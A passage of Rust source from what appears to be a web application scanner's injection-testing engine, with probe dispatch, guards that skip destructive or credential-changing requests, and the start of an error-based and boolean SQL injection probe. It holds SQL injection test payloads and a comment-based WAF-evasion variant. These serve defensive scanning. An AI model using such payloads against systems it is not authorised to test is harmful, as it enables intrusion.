                    &ssrf_sites,
                ),
            )
            .await
            {
                emit(f, &mut hits);
            }
        }
        if want("xss") {
            if let Some(f) = crate::probe::spent("xss", probe_xss(&client, &site)).await {
                emit(f, &mut hits);
            }
        }
        if want("lfi") {
            if let Some(f) =
                crate::probe::spent("lfi", probe_lfi(&client, &site, &baseline, &learned)).await
            {
                emit(f, &mut hits);
            }
        }
        if want("ssti") {
            if let Some(f) = crate::probe::spent("ssti", probe_ssti(&client, &site)).await {
                emit(f, &mut hits);
            }
        }
        if want("crlf") {
            if let Some(f) = crate::probe::spent("crlf", probe_crlf(&client, &site)).await {
                emit(f, &mut hits);
            }
        }
        // Named explicitly only. `want` treats an empty class list as
        // "everything", and this one must never be part of that: it changes the
        // target's state and cannot be undone from outside.
        if classes.iter().any(|c| c == "proto_pollution") {
            if let Some(f) = crate::probe::spent(
                "proto_pollution",
                probe_proto_pollution(&client, &site, &baseline),
            )
            .await
            {
                emit(f, &mut hits);
            }
        }
        // Its first request matches every record, so there is no narrower form to send.
        if want("nosql") && more_rows {
            if let Some(f) =
                crate::probe::spent("nosql", probe_nosql(&client, &site, &baseline)).await
            {
                emit(f, &mut hits);
            }
        }
        // Named explicitly only. Steps one to three are ordinary in-domain
        // requests, but the last one deliberately creates a valid-looking record
        // with an invalid value, and on a real application that can be a credit
        // rather than an error. That is a different kind of state change from a
        // SQL payload that errors out.
        if classes.iter().any(|c| c == "tampering") {
            if let Some(f) =
                crate::probe::spent("tampering", probe_tampering(&client, &site, &baseline)).await
            {
                emit(f, &mut hits);
            }
        }
        if want("deserialization") {
            if let Some(f) =
                crate::probe::spent("deserialization", probe_deserialization(&client, &site)).await
            {
                emit(f, &mut hits);
            }
        }
        if want("open_redirect") {
            if let Some(nr) = client_nr.as_ref() {
                if let Some(f) =
                    crate::probe::spent("open_redirect", probe_open_redirect(nr, &site)).await
                {
                    emit(f, &mut hits);
                }
            }
        }
        found += hits as i64;
    }
    // Did testing this endpoint change the application?
    //
    // Everything expensive found on 2026-09-11 was the scanner altering its own
    // target and nothing noticing: a settings link that put a session into
    // SSL-enforced mode, a password-change form that set a lab's admin password
    // to the crawl's sample value, a security-level switch flipped mid-pass.
    // Each showed up as fewer findings, which reads as a clean result. Guards
    // now stop the ones that can be recognised in advance; this is for the rest.
    //
    // One request, at the end, against the same site that produced the first
    // baseline. It cannot say what changed, only that something did, and that is
    // worth saying out loud rather than discovering three runs later.
    if let Some((site, was_status, was_len)) = first_baseline {
        // Twice, and both have to agree. A page that merely oscillates - a rotating
        // banner, an ad slot, a counter - differs from its own baseline about half
        // the time, and reporting that would put a warning on every scan of every
        // application that carries one. A target that MOVED stays moved.
        let after = send_site(&client, &site, &site.base_value).await;
        let after2 = send_site(&client, &site, &site.base_value).await;
        let verdict = |r: &Option<Resp>| -> Option<(u16, usize)> {
            r.as_ref().map(|x| (x.status, x.body.len()))
        };
        let moved = |now: Option<(u16, usize)>| -> bool {
            match now {
                None => true,
                Some((st, len)) => {
                    let class_changed = (was_status / 100) != (st / 100);
                    let grew = len.max(was_len) as f64;
                    let shrank = len.min(was_len) as f64;
                    let size_changed = grew > 0.0 && (grew - shrank) / grew > 0.25;
                    class_changed || size_changed
                }
            }
        };
        let persistent = moved(verdict(&after)) && moved(verdict(&after2));
        let changed = if !persistent {
            None
        } else {
            match &after {
                // Answering before and not now is the loudest version of this, and
                // the one that actually happened: Mutillidae's session was switched
                // to SSL-enforced mode, so every later request died in a handshake
                // against a port that speaks no TLS, and each one was recorded as an
                // endpoint that simply had nothing to say.
                None => Some("it does not answer at all now".to_string()),
                Some(now) => {
                    let class_changed = (was_status / 100) != (now.status / 100);
                    let grew = now.body.len().max(was_len) as f64;
                    let shrank = now.body.len().min(was_len) as f64;
                    // A quarter of the page is well past template noise and well
                    // short of flagging a page that merely carries a timestamp.
                    let size_changed = grew > 0.0 && (grew - shrank) / grew > 0.25;
                    if class_changed || size_changed {
                        Some(format!(
                            "it answered {} in {} bytes and now answers {} in {} bytes",
                            was_status,
                            was_len,
                            now.status,
                            now.body.len()
                        ))
                    } else {
                        None
                    }
                }
            }
        };
        if let Some(how) = changed {
            let _ = tx.send(json!({"type":"log","message": format!(
                "{} {} does not answer the way it did before this pass: {how}, with no payload \
                 either time. Something the pass sent changed the application rather than only \
                 measuring it, so treat this endpoint's results, and anything tested after it on \
                 the same session, as measured against a target that moved.",
                ep.method, ep.url
            )}));
        }
    }

    EndpointOutcome {
        found,
        starved: sites > 0 && starved == sites,
    }
}

/// Expand an endpoint into its fuzzable sites (query params, path segments,
/// body fields). `varying` carries the positions the corpus proved variable.
/// Does requesting this URL perform an action rather than read a page?
///
/// The crawler reports these and refuses to follow them. The injection pass was
/// then requesting them anyway, hundreds of times each, because an endpoint is an
/// endpoint once it reaches the list. On Mutillidae that meant every pass
/// re-enabled SSL enforcement on its own session, after which the target
/// answered every request with a redirect to a port that speaks no TLS: 93
/// requests that never answered and 23 sites skipped for "the endpoint did not
/// answer", in a run whose target was healthy throughout.
///
/// Same rule as the crawler's, and same reasoning: a verb in the query is a
/// button (`?do=toggle-security`, `?action=delete`), a verb in a path is usually
/// Does the method itself overwrite or destroy the resource?
///
/// POST is absent on purpose. It is the main injection surface and what it
/// creates is usually recoverable; the other three are not, and for them the
/// request is the damage rather than a test of it.
/// Methods this engine will send without `test_writes`, and the list is
/// deliberately the allowlist rather than a denylist of the destructive ones.
///
/// It used to be the denylist: DELETE, PUT and PATCH were destructive and
/// everything else was safe. That was sound only because the request builder
/// quietly turned every other method into a GET, so an unrecognised verb could
/// not do anything. Now that the caller's method is actually sent, a denylist
/// means a WebDAV MOVE, a cache PURGE or any vendor verb is treated as a
/// read. Inverting it costs nothing real: a method nobody has heard of needs
/// `test_writes` to be sent, which is the rail the option already states.
///
/// QUERY is here because reading with a body is its entire purpose (it is the
/// safe, cacheable counterpart to a POST-for-search), and it is the only
/// reason five of xssmaze's endpoints exist. POST is here because it is the
/// main injection surface and what it creates is usually recoverable, which is
/// the trade-off `test_writes` documents.
fn reads_only(method: &str) -> bool {
    matches!(
        method.to_ascii_uppercase().as_str(),
        "GET" | "HEAD" | "OPTIONS" | "POST" | "QUERY" | ""
    )
}

pub(crate) fn destroys_a_resource(method: &str) -> bool {
    !reads_only(method)
}

/// May a request of this method carry a payload that [`reaches_more_rows`], or a NoSQL
/// operator that matches every record?
///
/// On a read the worst it does is return more. On a POST the statement may be a
/// DELETE or an UPDATE, so it waits for `test_writes`.
fn may_reach_more_rows(method: &str, test_writes: bool) -> bool {
    test_writes || (reads_only(method) && !method.eq_ignore_ascii_case("POST"))
}

/// Can this payload make a SQL statement touch rows it would have left alone?
///
/// An OR adds rows to a WHERE. A comment or a `;` cuts off what follows the value:
/// in `UPDATE t SET age=<value> WHERE id=3` that is the whole WHERE, and in
/// `DELETE ... WHERE id=<value> AND owner=3` it is the owner check. An AND that
/// leaves the rest of the statement in place narrows a comparison with the value. Inside
/// an `IN (<value>)` it does not: see [`Site::holds_a_list`].
fn reaches_more_rows(payload: &str) -> bool {
    payload.contains("--")
        || payload.contains(['#', ';'])
        || payload
            .split(|c: char| !c.is_ascii_alphanumeric())
            .any(|w| w.eq_ignore_ascii_case("or"))
}

/// Hold `ep` to what is a test of it rather than a use of it, before anything is sent:
/// false when it must not be sent at all, and otherwise with the fields that would change a
/// credential or press a button gone from it. Each is said on `tx`.
///
/// An action named by the URL or by a recorded value skips the endpoint whole. One named by
/// a field, the `delete` button of a form that also saves, is not performed by a request
/// without the field, so only that goes. A page with nothing else is still tested where its
/// `path_is_tested`, and a form is not: sent without its button it may do something else.
/// This sat after the inventory, rate-limit, CORS, XXE
/// and exposure probes of the injection pass, which send the endpoint's URL as recorded, so
/// a `?action=delete` link was requested and DVWA's password-change link went out with its
/// password fields on it. Structure fuzzing did not have it at all, and sent a JSON
/// password change whole (action_rail.rs holds each).
pub(crate) fn keep_to_a_test(
    ep: &mut InjEndpoint,
    test_writes: bool,
    path_is_tested: impl Fn(&InjEndpoint) -> bool,
    tx: &mpsc::UnboundedSender<Value>,
) -> bool {
    // A capture can hand in a form's name as it was sent, `user%5Bemail%5D`, and it is encoded
    // again on its way out.
    if !ep.body_type.eq_ignore_ascii_case("json") {
        ep.body = decoded_fields(std::mem::take(&mut ep.body));
    }
    if is_an_action(&ep.method, &ep.url, &ep.body, test_writes, tx) {
        return false;
    }
    ep.params = decoded_names(&ep.url, &ep.params);
    // All the request carries: a parameter of the URL goes out with each test of another one,
    // whether or not it was handed in to be tested itself.
    let mut names = query_param_names(&ep.url);
    for name in ep.params.iter().chain(ep.body.iter().map(|b| &b.name)) {
        if !names.contains(name) {
            names.push(name.clone());
        }
    }
    // Drop the fields that could set the secret; keep the endpoint.
    //
    // The first version of this skipped the whole endpoint, on the reasoning that every
    // parameter rides in the same request. True, and too blunt: RailsGoat's account form is
    // `POST /users/1` with `user[password]`, `user[password_confirmation]` AND `user[id]`,
    // and `user[id]` is a SQL injection. Refusing the endpoint traded a real high-severity
    // finding for safety that did not need it.
    //
    // A request that does not carry a password field cannot set a password. So those fields
    // leave - from the declared params, from the body, and from the URL's own query, which
    // is where DVWA carries them - and everything else is tested as usual. If nothing
    // survives, there was nothing here but the credential change.
    let buttons = action_fields(&names);
    let secrets = credential_change(&names);
    if buttons.is_empty() && secrets.is_empty() {
        return true;
    }
    for n in buttons.iter().chain(&secrets) {
        ep.params.retain(|p| p != n);
        ep.body.retain(|f| f.name != *n);
        ep.url = drop_param(&ep.url, n);
    }
    let in_the_query = if ep.params.is_empty() {
        query_param_names(&ep.url).len()
    } else {
        ep.params.len()
    };
    let left = in_the_query + ep.body.len();
    let reads = !ep.method.eq_ignore_ascii_case("POST") && reads_only(&ep.method);
    let by_its_path = left == 0 && secrets.is_empty() && reads && path_is_tested(ep);
    let rest = if by_its_path {
        "Nothing else was declared here, so only its path is tested.".to_string()
    } else if left == 0 {
        "Nothing else was declared here, so the endpoint is not tested, nor is its path."
            .to_string()
    } else {
        format!("The remaining {left} field(s) are tested as usual.")
    };
    if !buttons.is_empty() {
        let _ = tx.send(json!({"type":"log","message": format!(
            "{} {}: {} field(s) named after an action were removed from the request ({}), \
             because handing one over is pressing its button. {rest}",
            ep.method, ep.url, buttons.len(), buttons.join(", "),
        )}));
    }
    if !secrets.is_empty() {
        let _ = tx.send(json!({"type":"log","message": format!(
            "{} {}: this is a credential-change form, so {} field(s) that could set the secret \
             were removed from the request ({}). A request without them cannot change the \
             credential. {rest}",
            ep.method, ep.url, secrets.len(), secrets.join(", "),
        )}));
    }
    left > 0 || by_its_path
}

/// Of `names`, the fields of one request, those that perform an action by being in it.
pub(crate) fn action_fields(names: &[String]) -> Vec<String> {
    names
        .iter()
        .filter(|n| action::in_name(n).is_some())
        .cloned()
        .collect()
}

/// Whether a request to `url` with the `body` as recorded performs an action, which is said
/// on `tx` when it does.
///
/// Testing a button can find a real bug, and it can also log the scan out, harden the
/// target, or delete a customer's data; the second outcome is not worth the first. A
/// `_method` that asks for DELETE is the method and not a button, so `test_writes` allows
/// it as it allows a DELETE.
pub(crate) fn is_an_action(
    method: &str,
    url: &str,
    body: &[BodyField],
    test_writes: bool,
    tx: &mpsc::UnboundedSender<Value>,
) -> bool {
    let named = action::in_url(url).map(|verb| (verb, "URL")).or_else(|| {
        body.iter()
            .find_map(|f| action::in_field(&f.name, &f.value))
            .map(|verb| (verb, "body"))
    });
    if let Some((verb, place)) = named {
        let _ = tx.send(json!({"type":"log","message": format!(
            "skipped {method} {url} without testing it: `{verb}` in its {place} names an action, \
             and requesting it performs that action. The crawler reports these and does not \
             follow them; neither does this. A finding behind a button is not worth logging the \
             scan out to reach."
        )}));
        return true;
    }
    let asks_for_delete = |name: &str, value: &str| {
        name.eq_ignore_ascii_case("_method") && value.trim().eq_ignore_ascii_case("delete")
    };
    let overridden = body.iter().any(|f| asks_for_delete(&f.name, &f.value))
        || query_param_names(url)
            .iter()
            .any(|n| current_value(url, n).is_some_and(|v| asks_for_delete(n, &v)));
    if overridden && !test_writes {
        let _ = tx.send(json!({"type":"log","message": format!(
            "skipped {method} {url} without sending anything at it: its `_method` field asks for \
             DELETE, so the request IS the damage. Untested here, not clean. {WITH_WRITES}"
        )}));
        return true;
    }
    false
}

/// Of `names`, the fields of one request, those to leave out of it: every one that could set
/// a credential when together they are a form that changes one, and none otherwise.
pub(crate) fn credential_change(names: &[String]) -> Vec<String> {
    if !changes_a_credential(names) {
        return Vec::new();
    }
    names
        .iter()
        .filter(|n| is_credential_field(n))
        .cloned()
        .collect()
}

/// A field that could SET a credential if it rides in the request.
pub(crate) fn is_credential_field(name: &str) -> bool {
    let n = name.to_ascii_lowercase();
    if SECRETS.iter().any(|w| n.contains(w)) {
        return true;
    }
    // These two are inside ordinary names as well (`passenger`, `pwa`), so they count only
    // where a word ends, with or without a number: `pass1`, `user_pass`, `newPass`, `pw2`.
    action::words(name).iter().any(|w| {
        let w = copied(w);
        w == "pw" || (w.ends_with("pass") && !matches!(w, "bypass" | "compass"))
    })
}

/// What a credential is called wherever it stands in a field's name.
const SECRETS: &[&str] = &["password", "passwd", "passphrase", "pwd", "secret"];

/// The word that `word` is a second copy of, or `word`: forms number their two passwords
/// (`pass2`) or put a letter or two before one of them (`repwd`, `cpassword`).
fn copied(word: &str) -> &str {
    let word = word.trim_end_matches(|c: char| c.is_ascii_digit());
    ["re", "c", "r"]
        .iter()
        .filter_map(|mark| word.strip_prefix(mark))
        .find(|w| SECRETS.contains(w) || matches!(*w, "pass" | "pw"))
        .unwrap_or(word)
}

/// Remove one parameter from a URL's query entirely.
pub(crate) fn drop_param(url: &str, name: &str) -> String {
    let Some((head, query)) = url.split_once('?') else {
        return url.to_string();
    };
    let kept: Vec<&str> = query
        .split('&')
        .filter(|pair| {
            let k = pair.split_once('=').map(|(k, _)| k).unwrap_or(pair);
            !pct_decode(k).eq_ignore_ascii_case(name)
        })
        .collect();
    if kept.is_empty() {
        head.to_string()
    } else {
        format!("{head}?{}", kept.join("&"))
    }
}

/// Would submitting this endpoint change a credential rather than test one?
///
/// DVWA's password-change exercise is a GET form:
/// `/vulnerabilities/csrf/?password_new=X&password_conf=X&Change=Change`. The
/// crawler found it, correctly, and the injection pass submitted it, which set
/// the admin password to the crawl's own sample value. Every later run then
/// failed to log in, and the findings that followed were measured against a
/// login page. A scanner that breaks the thing it is measuring produces numbers
/// nobody can use, and on a customer's application it is worse than useless.
///
/// The distinction that matters is between authenticating and changing. A login
/// form's `password` is one of the best SQL injection targets there is and must
/// stay testable. A form carrying a password AND a confirmation of it, the same
/// password twice under names that differ by a number, a prefix or how they say
/// password, an old one beside another, or a `new_password`/`password_new` pair,
/// is not a login form. That pairing is the
/// whole rule, and it is deliberately narrow: nothing here guesses from a verb
/// or a path, because a guess that skips an endpoint costs a real finding.
fn changes_a_credential(names: &[String]) -> bool {
    // The secrets met so far, by what is left of their names without a number or a prefix.
    let mut seen: HashMap<Vec<String>, String> = HashMap::new();
    let fields: HashSet<String> = names
        .iter()
        .filter(|n| is_credential_field(n))
        .map(|n| n.to_ascii_lowercase())
        .collect();
    names.iter().filter(|n| is_credential_field(n)).any(|name| {
        let n = name.to_ascii_lowercase();
        if ["conf", "repeat", "retype", "again", "verify", "new"]
            .iter()
            .any(|w| n.contains(w))
        {
            return true;
        }
        let words = action::words(name);
        // A second one says that there is a first, whatever that is called.
        if words.last().is_some_and(|w| w.ends_with('2'))
            || words
                .iter()
                .any(|w| w.ends_with('2') && is_credential_field(w))
        {
            return true;
        }
        if fields.len() > 1 && words.iter().any(|w| w == "old" || w == "current") {
            return true;
        }
        // Symfony names the two of a pair `first` and `second`.
        let marked = words
            .last()
            .is_some_and(|w| matches!(w.as_str(), "first" | "second" | "check"));
        let bare = words[..words.len() - usize::from(marked)]
            .iter()
            .filter(|w| !matches!(w.as_str(), "re" | "c" | "r"))
            .filter(|w| !w.chars().all(|c| c.is_ascii_digit()))
            .map(|w| match copied(w) {
                "password" | "passwd" | "passphrase" | "pwd" | "pass" | "pw" => "password",
                copied if is_credential_field(w) => copied,
                _ => w,
            })
            .map(str::to_string)
            .collect();
        seen.insert(bare, n.clone()).is_some_and(|first| first != n)
    })
}

fn sites_for(ep: &InjEndpoint, varying: &VaryingPaths) -> Vec<Site> {
    let method = ep.method.to_uppercase();
    let mut out = Vec::new();
    let qnames: Vec<String> = if ep.params.is_empty() {
        query_param_names(&ep.url)
    } else {
        ep.params.clone()
    };
    // Every declared query field with the value it would carry in an ordinary
    // submission, so each site can send the whole form rather than its own field
    // alone. A field already in the URL keeps that value; one the crawler found
    // in a form and the URL does not carry gets a benign placeholder, which is
    // enough for the `isset()` a PHP handler branches on.
    let siblings: Vec<(String, String)> = qnames
        .iter()
        .map(|n| {
            (
                n.clone(),
                current_value(&ep.url, n).unwrap_or_else(|| "1".to_string()),
            )
        })
        .collect();
    for name in qnames {
        let base = current_value(&ep.url, &name).unwrap_or_else(|| "1".to_string());
        out.push(Site {
            method: method.clone(),
            url: ep.url.clone(),
            query: siblings.clone(),
            loc: Loc::Query,
            param: name,
            base_value: base,
            body: Vec::new(),
            path_idx: 0,
        });
    }
    // Path segments carrying a value rather than route text. REST APIs put the
    // object key in the path (/users/{id}, /orgs/{slug}), so this reaches
    // injection that query and body fuzzing structurally cannot.
    //
    // Three sources of truth, strongest first:
    //   1. the endpoint declares them (OpenAPI `{id}`, or the asset graph's
    //      recorded request shape)
    //   2. the corpus shows the position varying between otherwise identical
    //      paths, which catches `/users/alice` where no heuristic would
    //   3. the segment merely looks like an identifier
    //
    // The third is a guess and is used only when the first two say nothing,
    // because a guess that fires on every wordy segment costs requests and
    // credibility on real targets.
    let path = path_only(&ep.url);
    let declared = declared_path_indices(ep);
    let observed: Vec<usize> = varying
        .get(&format!("{}{}", host_of(&ep.url), path))
        .map(|m| m.keys().copied().collect())
        .unwrap_or_default();
    let have_evidence = !declared.is_empty() || !observed.is_empty();
    for (i, seg) in path.split('/').enumerate() {
        if seg.is_empty() {
            continue;
        }
        let is_param = declared.contains(&i)
            || observed.contains(&i)
            || (!have_evidence && looks_like_id_seg(seg));
        if is_param {
            out.push(Site {
                method: method.clone(),
                url: ep.url.clone(),
                query: siblings.clone(),
                loc: Loc::Path,
                param: seg.to_string(),
                base_value: seg.to_string(),
                body: Vec::new(),
                path_idx: i,
            });
        }
    }
    if !ep.body.is_empty() {
        let loc = if ep.body_type.eq_ignore_ascii_case("json") {
            Loc::BodyJson
        } else {
            Loc::BodyForm
        };
        let body: Vec<(String, String, Option<String>)> = ep
            .body
            .iter()
            .map(|f| {
                let base = if f.value.is_empty() {
                    typed_default(f.ty.as_deref()).to_string()
                } else {
                    f.value.clone()
                };
                (f.name.clone(), base, f.ty.clone())
            })
            .collect();
        let bmethod = ep.method_with_body();
        for f in &ep.body {
            let base = body
                .iter()
                .find(|(k, _, _)| k == &f.name)
                .map(|(_, v, _)| v.clone())
                .unwrap_or_default();
            out.push(Site {
                method: bmethod.clone(),
                url: ep.url.clone(),
                query: siblings.clone(),
                loc,
                param: f.name.clone(),
                base_value: base,
                body: body.clone(),
                path_idx: 0,
            });
        }
    }
    // Request-header sites. These carry user-controlled values that back-ends routinely log or query
    // (X-Forwarded-For into an access-log INSERT, User-Agent into analytics), so they are a real SQLi /
    // injection surface that query+body fuzzing never touches. A benign baseline keeps the request
    // valid; the probes append their payloads to it. Kept to the few high-yield headers to bound cost.
    for (hname, hbase) in [
        ("X-Forwarded-For", "127.0.0.1"),
        ("User-Agent", "Mozilla/5.0"),
        ("Referer", "https://www.google.com/"),
    ] {
        out.push(Site {
            method: method.clone(),
            url: ep.url.clone(),
            query: siblings.clone(),
            loc: Loc::Header,
            param: hname.to_string(),
            base_value: hbase.to_string(),
            body: Vec::new(),
            path_idx: 0,
        });
    }

    out.truncate(MAX_SITES_PER_EP);
    out
}

/// Segment indices this endpoint declares as parameters.
fn declared_path_indices(ep: &InjEndpoint) -> Vec<usize> {
    if ep.path_params.is_empty() {
        return Vec::new();
    }
    let path = path_only(&ep.url);
    let segs: Vec<&str> = path.split('/').collect();
    let mut out = Vec::new();
    for spec in &ep.path_params {
        match spec {
            Value::Number(n) => {
                if let Some(i) = n.as_u64() {
                    if (i as usize) < segs.len() {
                        out.push(i as usize);
                    }
                }
            }
            Value::String(sv) => {
                let want = sv.trim_matches(|c| c == '{' || c == '}');
                if let Some(i) = segs.iter().position(|s| {
                    *s == sv.as_str()
                        || *s == want
                        || s.trim_matches(|c| c == '{' || c == '}') == want
                }) {
                    out.push(i);
                }
            }
            _ => {}
        }
    }
    out.sort_unstable();
    out.dedup();
    out
}

/// Path positions that demonstrably vary across the endpoint corpus.
///
/// Two requests that agree on every segment except position `i` are proof that
/// position `i` carries a value rather than route text: `/users/alice` beside
/// `/users/bob` says segment 1 is a parameter, and says it about a segment no
/// shape heuristic would ever accept, because "alice" looks exactly like a
/// static route.
///
/// This is the difference between guessing what an identifier looks like and
/// observing what actually moves. It only ever adds sites, and it says nothing
/// about positions it has not seen vary, so a corpus of one endpoint falls
/// through to the shape heuristic unchanged.
type VaryingPaths = HashMap<String, HashMap<usize, Vec<String>>>;

/// Positions the corpus proves variable, and the values seen at each. The
/// values matter as much as the positions: two different identifiers at the
/// same position are two different objects, which is what the public-exposure
/// oracle compares.
fn varying_path_indices(endpoints: &[InjEndpoint]) -> VaryingPaths {
    // key: host + segment count + the segments with position i blanked.
    let mut buckets: HashMap<(String, usize, usize, String), HashSet<String>> = HashMap::new();
    // `/account/logout` beside `/account/profile` is an action and not another account, and
    // a value kept here is requested in the place of its neighbour's.
    for ep in endpoints
        .iter()
        .filter(|e| action::in_url(&e.url).is_none())
    {
        let host = host_of(&ep.url);
        let path = path_only(&ep.url);
        let segs: Vec<&str> = path.split('/').collect();
        for i in 0..segs.len() {
            if segs[i].is_empty() {
                continue;
            }
            let mut masked = segs.clone();
            masked[i] = "\u{0}";
            let key = (host.clone(), segs.len(), i, masked.join("/"));
            buckets.entry(key).or_default().insert(segs[i].to_string());
        }
    }
    let mut varying: VaryingPaths = HashMap::new();
    for ((host, _len, i, masked), values) in buckets {
        if values.len() < 2 {
            continue; // one observation is not evidence of anything
        }
        let mut all: Vec<String> = values.iter().cloned().collect();
        all.sort();
        for v in &values {
            let concrete = masked.replace('\u{0}', v);
            varying
                .entry(format!("{host}{concrete}"))
                .or_default()
                .insert(i, all.clone());
        }
    }
    varying
}

fn host_of(url: &str) -> String {
    let after = url.split("://").nth(1).unwrap_or(url);
    after
        .split(['/', '?', '#'])
        .next()
        .unwrap_or("")
        .to_string()
}

fn looks_like_id_seg(seg: &str) -> bool {
    if seg.is_empty() {
        return false;
    }
    if seg.chars().all(|c| c.is_ascii_digit()) {
        return true; // numeric id
    }
    let dashes = seg.matches('-').count();
    if seg.len() >= 32 || (dashes >= 4 && seg.len() >= 30) {
        return true; // uuid / long token
    }
    seg.len() >= 4
        && seg.chars().any(|c| c.is_ascii_digit())
        && seg
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
}

fn path_only(url: &str) -> String {
    let after = url.split("://").nth(1).unwrap_or(url);
    // The query goes first: in `example.com?next=/login` the only slash is inside it.
    let before_query = after.split(['?', '#']).next().unwrap_or("");
    let start = before_query.find('/').unwrap_or(before_query.len());
    before_query[start..].to_string()
}

/// Rebuild `url` with path segment `idx` replaced by the percent-encoded `value`.
fn set_path_seg(url: &str, idx: usize, value: &str) -> String {
    let (scheme, rest) = match url.split_once("://") {
        Some((s, r)) => (format!("{s}://"), r),
        None => (String::new(), url),
    };
    let (authority, tail) = match rest.find('/') {
        Some(p) => (&rest[..p], &rest[p..]),
        None => (rest, ""),
    };
    let (path, suffix) = match tail.find(['?', '#']) {
        Some(p) => (&tail[..p], &tail[p..]),
        None => (tail, ""),
    };
    let mut segs: Vec<String> = path.split('/').map(|s| s.to_string()).collect();
    if idx < segs.len() {
        segs[idx] = pct_encode(value);
    }
    format!("{scheme}{authority}{}{suffix}", segs.join("/"))
}

async fn send_site(client: &Client, site: &Site, value: &str) -> Option<Resp> {
    let (url, body) = site.render(value);
    let headers = site.header_override(value);
    send_with(
        client,
        &site.method,
        &url,
        body.as_ref().map(|(b, c)| (b.as_str(), *c)),
        &headers,
    )
    .await
}

// ---------------------------------------------------------------- SQLi
async fn probe_sqli(
    client: &Client,
    site: &Site,
    baseline: &Resp,
    more_rows: bool,
) -> Option<Value> {
    // 1) error-based: an unbalanced quote yields a DB error the baseline lacks; a
    //    balanced-quote control must NOT error (else the app just always errors).
    let base = &site.base_value;
    if !is_sql_error(&baseline.body) {
        for q in ["'", "\""] {
            let broken = send_site(client, site, &format!("{base}{q}")).await;
            if let Some(r) = &broken {
                if is_sql_error(&r.body) {
                    let ctrl = send_site(client, site, &format!("{base}{q}{q}")).await;
                    let ctrl_clean = ctrl.map(|c| !is_sql_error(&c.body)).unwrap_or(false);
                    let again = send_site(client, site, &format!("{base}{q}")).await;
                    if ctrl_clean && again.map(|a| is_sql_error(&a.body)).unwrap_or(false) {
                        return Some(finding(
                            "sqli",
                            "SQL injection (error-based)",
                            "high",
                            site,
                            format!(
                                "Injecting a single unbalanced quote into the {} produced a database error, and a balanced quote did not -- the value reaches a SQL statement unparameterised.",
                                site.where_label()
                            ),
                        ));
                    }
                }
            }
        }
    }
    // 2) syntax-break differential: a lone quote/paren makes the app ERROR (5xx or a stack-trace
    //    page) while the doubled one does NOT. This catches the common case where the DB error is
    //    swallowed into a generic 500 / custom error page, so `is_sql_error` never matches (e.g. an
    //    ASP.NET NullReference after the query fails).
    //
    //    That much is also true of anything that only needs its quotes balanced: a search query
    //    language, a shell-style tokeniser. So a value that is balanced and still not SQL, a bare
    //    word between two literals, has to fail as well. A statement built by concatenation cannot
    //    parse it; a parser that counts quotes has no objection.
    let mut unhandled = None;
    if !is_server_error(baseline.status, &baseline.body) {
        for brk in ["'", "\"", ")"] {
            let breaks = async || {
                send_site(client, site, &format!("{base}{brk}"))
                    .await
                    .is_some_and(|r| is_server_error(r.status, &r.body))
            };
            if !breaks().await {
                continue;
            }
            // Doubling the quote is the minimal repair that PRESERVES the query's meaning: it
            // stays inside the string literal, so the same rows match and the app takes the same
            // code path. Commenting the rest out is no substitute: it can turn a query that
            // matched nothing into one that matches a row, which the app then acts on and may
            // fail over for reasons that are not SQL at all.
            let Some(doubled) = send_site(client, site, &format!("{base}{brk}{brk}"))
                .await
                .filter(|r| !is_server_error(r.status, &r.body))
            else {
                continue;
            };
            // Did the word between two literals fail? None when it was not answered, or was
            // refused with a status of its own: a filter that turns the value away says
            // nothing about the parser behind it.
            let word_fails = async |word: &str| {
                let r = send_site(client, site, &format!("{base}{brk}{word}{brk}")).await?;
                if is_server_error(r.status, &r.body) {
                    return Some(true);
                }
                let taken = r.status == baseline.status
                    || (r.status == doubled.status && matches!(r.status, 200..=399 | 404));
                taken.then_some(false)
            };
            let mut word_between = word_fails(" cfx ").await;
            if word_between.is_none() {
                // The same value to SQL, for a filter that objects to the spaces.
                word_between = word_fails("/**/cfx/**/").await;
            }
            if !breaks().await {
                continue;
            }
            match word_between {
                Some(true) => {
                    return Some(finding(
                        "sqli",
                        "SQL injection (error-based, differential)",
                        "high",
                        site,
                        format!(
                            "An unbalanced `{brk}` in the {} triggered a server error and the doubled `{brk}{brk}` returned normally, while a balanced value that is not valid SQL (a bare word between two literals) failed as well -- the value breaks and re-balances a SQL statement, so it is injected unparameterised (the DB error is masked behind a generic error page).",
                            site.where_label()
                        ),
                    ));
                }
                other => {
                    let sql = match other {
                        Some(_) => {
                            "A balanced value that is not valid SQL returned normally too, so this does not point to SQL injection."
                        }
                        None => {
                            "Whether that parser is SQL is not known: the balanced values that would tell, which are not valid SQL, were refused or not answered."
                        }
                    };
                    unhandled.get_or_insert_with(|| {
                        finding(
                            "unhandled_input",
                            "Unhandled input (unbalanced delimiter)",
                            "low",
                            site,
                            format!(
                                "An unbalanced `{brk}` in the {} triggered a server error, twice, and the doubled `{brk}{brk}` did not -- the value reaches a parser that needs the delimiter closed, and its error is not handled. {sql}",
                                site.where_label()
                            ),
                        )
                    });
                }
            }
        }
    }
    // 3) boolean-based
    // AND-pairs FIRST: they are the reliable test when the base value is a VALID identifier that
    // already returns a row (e.g. ?RecNo=16530062). There, an OR-tautology changes nothing the app
    // shows (the row still matches), so OR-pairs don't differentiate - but `AND 1=2` drops the row and
    // `AND 1=1` keeps it, a strong true/false split. Numeric context (no quote) with and without a
    // trailing comment, then the quoted string form. OR-pairs stay for params whose base value
    // normally returns NOTHING (search boxes, login fields), where the tautology is what reveals it.
    // The `/**/`-comment pair is a WAF-evasion variant of the numeric AND-pair: inline comments for
    // whitespace slip past filters that block ` AND `/`OR ` with spaces.
    // Kept in parts, so that a NOT can go in front of the comparison: see `Conditions`.
    let mut pairs = vec![
        (" AND ", "1=1", "1=2", ""),
        (" AND ", "1=1", "1=2", "-- -"),
        ("/**/AND/**/", "1=1", "1=2", ""),
        ("' AND ", "'1'='1", "'1'='2", ""),
        ("' OR ", "'1'='1", "'1'='2", ""),
        (" OR ", "1=1", "1=2", "-- -"),
    ];
    let held_back =
        |payload: &str| !more_rows && (site.holds_a_list() || reaches_more_rows(payload));
    pairs.retain(|(joined, _, _, end)| !held_back(joined) && !held_back(end));
    // Noise floor: sample the base once more and require the true/false split to clear its jitter, so
    // a page that just wobbles run-to-run (CSRF token, timestamp, ad slot) is not misread as an oracle.
    let mut normal = Normal::of(baseline, 24);
    if let Some(r) = send_site(client, site, base).await {
        normal.add(&r);
    }
    for (joined, holds, fails, end) in pairs {
        let not = if joined.contains("/**/") {
            "NOT/**/"
        } else {
            "NOT "
        };
